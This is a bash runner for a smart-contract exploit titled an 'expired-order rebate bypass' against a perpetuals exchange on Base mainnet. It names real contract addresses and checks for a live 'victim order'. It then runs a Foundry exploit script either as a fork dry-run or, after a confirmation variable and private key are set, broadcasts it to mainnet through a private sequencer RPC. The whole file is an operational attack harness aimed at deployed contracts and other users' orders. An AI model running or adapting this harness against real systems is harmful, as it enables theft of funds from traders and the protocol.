#!/usr/bin/env bash
# EX-30 PredictEX expired-order rebate bypass (Base 8453) guarded runner.
# Default: read-only preflight/dry-run (NO broadcast). Broadcast requires --broadcast AND
# CONFIRM_BROADCAST=YES_BROADCAST_EX30. No keys/RPC URLs are stored in this package.
set -euo pipefail
cd "$(dirname "$0")"

MODE="dry-run"
if [ "${1:-}" = "--broadcast" ]; then MODE="broadcast"; fi
if [ "${1:-}" = "--dry-run" ] || [ -z "${1:-}" ]; then MODE="dry-run"; fi
if [ "${1:-}" != "" ] && [ "${1:-}" != "--broadcast" ] && [ "${1:-}" != "--dry-run" ]; then echo "usage: $0 [--dry-run|--broadcast]"; exit 2; fi

: "${RPC_URL:?ABORT: export RPC_URL (Base mainnet RPC, chain id 8453)}"
PERP="0x38c4E93bac87b2fb96931dAB876Bb683D388f1A8"
LOB_FACTORY="0x022B24680fEc37C8BD5a58eE7F1832b2C5653A59"
PID="${EX30_PERP_ID:-100000}"

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL" 2>/dev/null || true)"
[ "$CHAIN_ID" = "8453" ] || { echo "ABORT: chain-id '$CHAIN_ID' != 8453 (Base)" >&2; exit 1; }
BLOCK="$(cast block-number --rpc-url "$RPC_URL")"
BLOCK_TS="$(cast block "$BLOCK" --rpc-url "$RPC_URL" | awk '/^timestamp/{print $2; exit}')"
LOB="$(cast call "$PERP" 'getOrderBookAddress(uint24)(address)' "$PID" --rpc-url "$RPC_URL" | awk '{print $1}')"
OC="$(cast call "$LOB" 'orderCount()(uint256)' --rpc-url "$RPC_URL" | awk '{print $1}')"
ORACLE_TS="$(cast call "$PERP" 'getOracleUpdateTime(uint24)(uint256)' "$PID" --rpc-url "$RPC_URL" | awk '{print $1}')"
CLOSED="$(cast call "$PERP" 'isPerpMarketClosed(uint24)(bool)' "$PID" --rpc-url "$RPC_URL" | awk '{print $1}')"
STATE="$(cast call "$PERP" 'getPerpetualState(uint24)(uint8)' "$PID" --rpc-url "$RPC_URL" | awk '{print $1}')"
BROKER_COUNT="$(cast call "$LOB_FACTORY" 'brokerCount()(uint256)' --rpc-url "$RPC_URL" | awk '{print $1}')"
echo "PREFLIGHT chain=$CHAIN_ID block=$BLOCK timestamp=$BLOCK_TS perp=$PID orderBook=$LOB orderCount=$OC oracleUpdateTime=$ORACLE_TS perpState=$STATE marketClosed=$CLOSED brokerCount=$BROKER_COUNT"
AGE=$((BLOCK_TS - ORACLE_TS))
echo "PREFLIGHT oracleAgeSec=$AGE maxAllowedAgeSec=3"
[ "$OC" != "0" ] || { echo "ABORT: NO-GO: orderCount=0 on order book $PID; no victim order exists to expire. Expected net now = \$0. See ../REPORT.md." >&2; exit 1; }
[ "$CLOSED" = "false" ] || { echo "ABORT: NO-GO: market $PID is closed (stale oracle $ORACLE_TS vs block $BLOCK_TS, age ${AGE}s)." >&2; exit 1; }
[ "$AGE" -le 3 ] || { echo "ABORT: NO-GO: oracle age ${AGE}s > MAX_ORACLE_AGE_SEC=3; executeOrders will revert 'outdated oracles'." >&2; exit 1; }

DIGEST="${EX30_ORDER_DIGEST:-}"
[ -n "$DIGEST" ] || { echo "ABORT: set EX30_ORDER_DIGEST to the active expired victim order digest (find via pollRange/getOrders on the order book)" >&2; exit 1; }
STATUS="$(cast call "$LOB" 'getOrderStatus(bytes32)(uint8)' "$DIGEST" --rpc-url "$RPC_URL" | awk '{print $1}')"
echo "PREFLIGHT digest=$DIGEST status=$STATUS (2=OPEN)"
[ "$STATUS" = "2" ] || { echo "ABORT: order digest is not OPEN" >&2; exit 1; }

if [ "$MODE" = "dry-run" ]; then
  if [ -n "${PRIVATE_KEY:-}" ]; then
    echo "DRY-RUN: forge script simulation (no --broadcast) perp=$PID digest=$DIGEST"
    EX30_DRY_RUN=1 ORDER_DIGEST="$DIGEST" EX30_PERP_ID="$PID" forge script script/Exploit.s.sol:Exploit --fork-url "$RPC_URL" -vvvv
  else
    echo "DRY-RUN: PRIVATE_KEY not set -> read-only preflight-only script (no signing)"
    EX30_PREFLIGHT_ONLY=1 EX30_PERP_ID="$PID" forge script script/Exploit.s.sol:Exploit --fork-url "$RPC_URL" -vvvv
  fi
  exit 0
fi

[ "${CONFIRM_BROADCAST:-}" = "YES_BROADCAST_EX30" ] || { echo "ABORT: broadcast requires CONFIRM_BROADCAST=YES_BROADCAST_EX30" >&2; exit 1; }
: "${PRIVATE_KEY:?ABORT: export PRIVATE_KEY locally for broadcast (never in a file)}"
SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
echo "BROADCAST ENABLED chain=8453 perp=$PID sender=$SENDER digest=$DIGEST executor=${EX30_EXECUTOR_ADDRESS:-$SENDER}; private sequencer RPC via RPC_URL"
ORDER_DIGEST="$DIGEST" EX30_PERP_ID="$PID" forge script script/Exploit.s.sol:Exploit --rpc-url "$RPC_URL" --broadcast --slow -vvvv
